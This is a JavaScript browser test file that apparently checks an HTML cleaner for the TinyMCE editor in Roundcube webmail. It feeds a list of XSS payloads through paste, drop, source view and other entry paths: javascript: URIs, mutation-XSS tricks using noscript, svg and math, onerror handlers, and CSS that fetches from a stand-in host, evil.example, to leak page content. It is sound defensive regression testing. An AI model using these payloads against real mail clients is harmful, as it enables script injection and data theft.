// SPDX-License-Identifier: MIT
// Runs in a real browser against the payload's TinyMCE and Roundcube editor.js; see run.sh.
// Every advisory payload goes in through every path a browser has into the editor.
(function () {
  'use strict';

  var ROWS = [
    ['vg35', 'iframe object', '<img class="mce-object mce-object-iframe" data-mce-object="iframe" data-mce-p-src="javascript:alert(1)" src="data:image/gif;base64,R0lGODlhAQABAAAAACw=">'],
    ['vg35', 'script object', '<img data-mce-object="script" data-mce-html="%3Cscript%3Ealert(1)%3C%2Fscript%3E">'],
    ['vg35', 'video srcdoc', '<span class="mce-preview-object" data-mce-object="video" data-mce-p-srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;" data-mce-html="x"></span>'],
    ['vg35', 'upper case', '<IMG DATA-MCE-OBJECT="iframe" DATA-MCE-P-SRC="javascript:alert(1)">'],
    ['q742', 'href', '<a href="https://example.com/" data-mce-href="javascript:alert(1)">x</a>'],
    ['q742', 'src', '<img src="https://example.com/a.png" data-mce-src="javascript:alert(1)">'],
    ['q742', 'style', '<p style="color:red" data-mce-style="background:url(javascript:alert(1))">x</p>'],
    ['q742', 'unquoted', '<a href=https://example.com/ data-mce-href=javascript:alert(1)>x</a>'],
    ['w9jx', 'noscript title', '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></p></noscript>'],
    ['w9jx', 'nested', '<div><noscript><noscript><img src=x onerror=alert(1)></noscript></noscript></div>'],
    ['w9jx', 'upper case', '<NoScript><style></NoScript><img src=x onerror=alert(1)></style></NoScript>'],
    ['w9jx', 'broken tag', '<noscript<img src=x onerror=alert(1)>><noscript/><img src=x onerror=alert(2)>'],
    ['v98h', 'protected comment', '<!--mce:protected %3Cscript%3Ealert(1)%3C%2Fscript%3E--><p>x</p>'],
    ['other', 'media embeds', '<iframe src="javascript:alert(1)"></iframe><object data="x.swf"></object><embed src="x.swf"><script>alert(1)</script>'],
    ['other', 'svg', '<svg><a data-mce-href="javascript:alert(1)"><text>x</text></a><animate onbegin=alert(1)></svg>'],
    ['mxss', 'title closes noscript', '<p title="</noscript><img src=x onerror=alert(1)>">x</p>'],
    ['mxss', 'title opens comment', '<p title="<!--"><img src=x onerror=alert(1)>--></p>'],
    ['mxss', 'data-mce text in title', '<a href="https://example.com/" title="&quot; data-mce-href=&quot;javascript:alert(1)">x</a>'],
    ['mxss', 'caret breaks attribute', '<a href="https://example.com/" title="{$caret} data-mce-href=javascript:alert(1) x=">x</a>'],
    ['mxss', 'math mglyph style', '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>'],
    ['mxss', 'svg p style', '<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">'],
    ['mxss', 'form math', '<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>'],
    ['mxss', 'pre newline', '<pre>\n\n<img src=x onerror=alert(1)></pre>'],
    ['mxss', 'marker lookalike', '<span id="mce_marker" data-mce-type="bookmark">&#xFEFF;</span><img src=x onerror=alert(1)>'],
    ['mxss', 'entity scheme', '<a href="&#106;ava&#x09;script:alert(1)">x</a><a href=" java\nscript:alert(1)">y</a>'],
    ['mxss', 'css escape url', '<p style="background:url(&quot;java\\73 cript:alert(1)&quot;)">x</p>'],
    ['mxss', 'caret placeholder', '<p title="{$caret}">x{$caret}<img src=x onerror=alert(1)></p>'],
    ['mxss', 'style breaks out', '<div><style>p{color:red}</style><img src=x onerror=alert(1)><style>a{}</sty' + 'le><img src=x onerror=alert(2)></style></div>'],
    ['mxss', 'style scheme', '<div><style>p{background:url(javascript:alert(1))}</style><style type="text/css" onload="alert(2)">p{}</style><p>x</p></div>'],
    ['mxss', 'style fetches', '<div><style>p[title^=a]{background:url(https://evil.example/a)}</style><style>@font-face{font-family:k;src:url(//evil.example/k.woff);unicode-range:U+61}body{font-family:k}</style><style>p{background:image-set("https://evil.example/b" 1x)}</style><style>@media all{p{background:url(/x)}}</style><style>p[title^=a]{background:url("https://evil.example/c)")}</style><style>p{background:url(\'https://evil.example/d"\')}</style><style>p{background:url("data:image/png;x" ) , url("https://evil.example/e)")}</style><style>p{background:url(/**/"https://evil.example/f")}</style><style>p{background:image("https://evil.example/g")}</style><style>p{background:cross-fade("https://evil.example/h", "https://evil.example/i", 50%)}</style><p>x</p></div>'],
    ['mxss', 'style caret', '<div><style>p{}{$caret}</style><p>x</p></div>'],
    ['other', 'whole document', '<html><head><script>alert(1)</script></head><body data-mce-style="x" onload="alert(1)"><p data-mce-bogus="1">x</p></body></html>']
  ];
  // Ordinary mail must leave the editor exactly as it does without the cleaner (run.sh compares).
  var KEEP = [
    ['quoted reply', '<p>Hi</p><blockquote type="cite"><div class="pre">quoted <b>text</b></div></blockquote>'],
    ['signature', '<div id="_rc_sig">-- <br>Jo <a href="mailto:jo@example.com">jo@example.com</a></div>'],
    ['table', '<table border="1" cellpadding="2"><tbody><tr><td colspan="2" style="color: red;">x</td></tr></tbody></table>'],
    ['pasted image', '<p><img src="data:image/png;base64,iVBORw0KGgo=" alt="i"></p>'],
    ['reply css', '<div id="replybody1"><style>#replybody1 .v1MsoNormal{color:#1f497d;font-family:Calibri}@media screen{#replybody1 p{margin:0}}#replybody1 td{background:url(cid:bg1)}</style><p class="v1MsoNormal">Hello</p></div>'],
    ['anchor', '<p><a name="top"></a>x <a href="#top">up</a></p>'],
    ['link', '<p><a href="https://example.com/?a=1&amp;b=2" target="_blank">l</a> <a href="cid:part1">c</a> <img src="./?_task=mail&amp;_action=display-attachment&amp;_id=1"></p>'],
    ['formatting', '<p style="font-family: Arial; font-size: 12pt;"><span style="color: #ff0000; background-color: yellow;">r</span> <font face="Verdana" color="blue">f</font></p><ul><li>a</li></ul><ol start="3"><li>b</li></ol><pre>\n code</pre><p>Total $5 (US$)</p>']
  ];
  var PATHS = ['paste', 'drop', 'source view', 'insertContent', 'setContent', 'text snippet'];
  var fired = {};

  function wait(ms) { return new Promise(function (r) { setTimeout(r, ms); }); }

  function arm(win) {
    win.alert = function (x) { fired[String(x)] = 1; };
  }

  function payload(html, id) {
    return html.replace(/alert\((\d)\)/g, function (m, n) { return 'alert(\'' + id + '#' + n + '\')'; })
      .replace(/alert%28(\d)%29/g, function (m, n) { return 'alert%28\'' + id + '#' + n + '\'%29'; });
  }

  // What leaves the editor (getContent: the sent mail and the draft) and what sits in it.
  function unsafe(html, live) {
    var doc = new DOMParser().parseFromString('<!DOCTYPE html><body>' + html, 'text/html'), found = [];
    var walker = doc.createTreeWalker(doc.body, NodeFilter.SHOW_COMMENT);
    if (!live && walker.nextNode()) {
      found.push('comment');
    }
    doc.body.querySelectorAll('*').forEach(function (n) {
      var tag = n.localName;
      if (/^(script|noscript|iframe|frame|object|embed|video|audio|source|meta|base|link|svg|math)$/.test(tag)) {
        found.push('element ' + tag);
      }
      if (tag === 'style' && /javascript:|expression|@import|@font-face|image-set|evil\.example|url\(\s*["']?(https?:|\/)|<|\$|mce_marker/i.test(n.textContent)) {
        found.push('style ' + n.textContent);
      }
      Array.prototype.forEach.call(n.attributes, function (a) {
        var name = a.name.toLowerCase();
        var mce = /^data-mce-(href|src|style|bogus|selected)$/.test(name);
        if (/^on/.test(name) || name === 'srcdoc' || name === 'formaction'
          || (/^data-/.test(name) && !(live && mce))
          || /^\s*(javascript|vbscript|data:text)/i.test(a.value)
          || (!/^(title|alt)$/.test(name) && /javascript:|vbscript:/i.test(a.value))) {
          found.push('attribute ' + tag + ' ' + name + '="' + a.value + '"');
        }
      });
    });
    return found;
  }

  function dataTransfer(html) {
    var dt = new DataTransfer();
    dt.setData('text/html', html);
    dt.setData('text/plain', 'x');
    return dt;
  }

  async function put(ed, path, html) {
    var body = ed.getBody();
    if (path === 'paste') {
      ed.focus();
      body.dispatchEvent(new ClipboardEvent('paste', { clipboardData: dataTransfer(html), bubbles: true, cancelable: true }));
    } else if (path === 'drop') {
      var r = body.getBoundingClientRect();
      body.dispatchEvent(new DragEvent('drop', { dataTransfer: dataTransfer(html), bubbles: true, cancelable: true, clientX: r.left + 5, clientY: r.top + 5 }));
    } else if (path === 'source view') {
      ed.execCommand('mceCodeEditor');
      await wait(100);
      var area = document.querySelector('.tox-dialog textarea');
      if (!area) {
        throw new Error('source view did not open');
      }
      area.value = html;
      area.dispatchEvent(new Event('input', { bubbles: true }));
      document.querySelector('.tox-dialog__footer .tox-button:not(.tox-button--secondary)').click();
    } else if (path === 'text snippet') {
      // rcube_text_editor.replace() inserts a response this way; TinyMCE does not escape it.
      ed.selection.setContent(html, { format: 'text' });
    } else if (path === 'insertContent') {
      ed.insertContent(html);
    } else {
      ed.setContent(html);
    }
    await wait(150);
  }

  // The sent message opened by a mail client that runs what it is given.
  async function render(html) {
    var frame = document.createElement('iframe');
    document.body.appendChild(frame);
    arm(frame.contentWindow);
    frame.contentWindow.document.open();
    frame.contentWindow.document.write(html);
    frame.contentWindow.document.close();
    await wait(150);
    frame.remove();
  }

  var PNG = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==';

  // A pasted or dropped image file reaches the editor as <img src="blob:...">.
  async function imageFile(ed, path) {
    var bytes = Uint8Array.from(atob(PNG), function (c) { return c.charCodeAt(0); });
    var dt = new DataTransfer(), body = ed.getBody();
    dt.items.add(new File([bytes], 'shot.png', { type: 'image/png' }));
    ed.focus();
    if (path === 'paste file') {
      body.dispatchEvent(new ClipboardEvent('paste', { clipboardData: dt, bubbles: true, cancelable: true }));
    } else {
      var r = body.getBoundingClientRect();
      body.dispatchEvent(new DragEvent('drop', { dataTransfer: dt, bubbles: true, cancelable: true, clientX: r.left + 5, clientY: r.top + 5 }));
    }
    // The paste plugin reads the file asynchronously.
    for (var t = 0; t < 30 && !body.querySelector('img'); t++) {
      await wait(100);
    }
    var img = body.querySelector('img');
    return img && /^blob:/.test(img.getAttribute('src') || '') ? [] : ['image lost its src: ' + body.innerHTML];
  }

  // A drop where the paste plugin finds no caret falls through to the browser's own insert.
  async function dropNoCaret(ed, inside) {
    var body = ed.getBody(), dt = dataTransfer('<p data-mce-href="javascript:alert(1)">x</p>');
    if (inside) {
      body.dispatchEvent(new DragEvent('dragstart', { bubbles: true }));
    }
    var ev = new DragEvent('drop', { dataTransfer: dt, bubbles: true, cancelable: true, clientX: -50, clientY: -50 });
    body.dispatchEvent(ev);
    body.dispatchEvent(new DragEvent('dragend', { bubbles: true }));
    await wait(100);
    if (inside) {
      return ev.defaultPrevented ? ['a move inside the editor was refused'] : [];
    }
    return ev.defaultPrevented ? [] : ['left to the browser, uncleaned'];
  }

  async function run(ed) {
    var results = [];
    arm(window);
    for (var r = 0; r < ROWS.length; r++) {
      for (var p = 0; p < PATHS.length; p++) {
        var id = r + '.' + p, row = ROWS[r];
        ed.setContent('');
        arm(ed.getWin());
        var problems = [];
        try {
          await put(ed, PATHS[p], payload(row[2], id));
          var out = ed.getContent();
          problems = unsafe(ed.getBody().innerHTML, true).map(function (s) { return 'in the editor: ' + s; })
            .concat(unsafe(out, false).map(function (s) { return 'in getContent: ' + s; }));
          ed.setContent(out);
          await wait(100);
          await render(ed.getContent());
        } catch (e) {
          problems.push('error: ' + e.message);
        }
        Object.keys(fired).forEach(function (k) {
          if (k.indexOf(id + '#') === 0) {
            problems.push('script ran: alert(' + k + ')');
          }
        });
        results.push({ advisory: row[0], row: row[1], path: PATHS[p], problems: problems });
      }
    }
    for (var f = 0; f < 2; f++) {
      var fpath = f ? 'drop file' : 'paste file', fprob;
      ed.setContent('');
      try {
        fprob = await imageFile(ed, fpath);
      } catch (e) {
        fprob = ['error: ' + e.message];
      }
      results.push({ advisory: 'image', row: 'image file', path: fpath, problems: fprob });
    }
    for (var d = 0; d < 2; d++) {
      ed.setContent('<p>y</p>');
      var dprob;
      try {
        dprob = await dropNoCaret(ed, d === 1);
      } catch (e) {
        dprob = ['error: ' + e.message];
      }
      results.push({ advisory: 'drop', row: d ? 'internal move, no caret' : 'outside drop, no caret', path: 'drop', problems: dprob });
    }
    for (var k = 0; k < KEEP.length; k++) {
      for (var q = 0; q < PATHS.length; q++) {
        ed.setContent('');
        var content = null, errors = [];
        try {
          await put(ed, PATHS[q], KEEP[k][1]);
          content = ed.getContent();
        } catch (e) {
          errors.push('error: ' + e.message);
        }
        results.push({ advisory: 'keep', row: KEEP[k][0], path: PATHS[q], problems: errors, content: content });
      }
    }
    return results;
  }

  window.shcp_editor_rows = function (ed) {
    return run(ed).then(function (results) {
      return { cleaner: typeof window.shcp_editor_clean === 'function', results: results };
    });
  };
})();
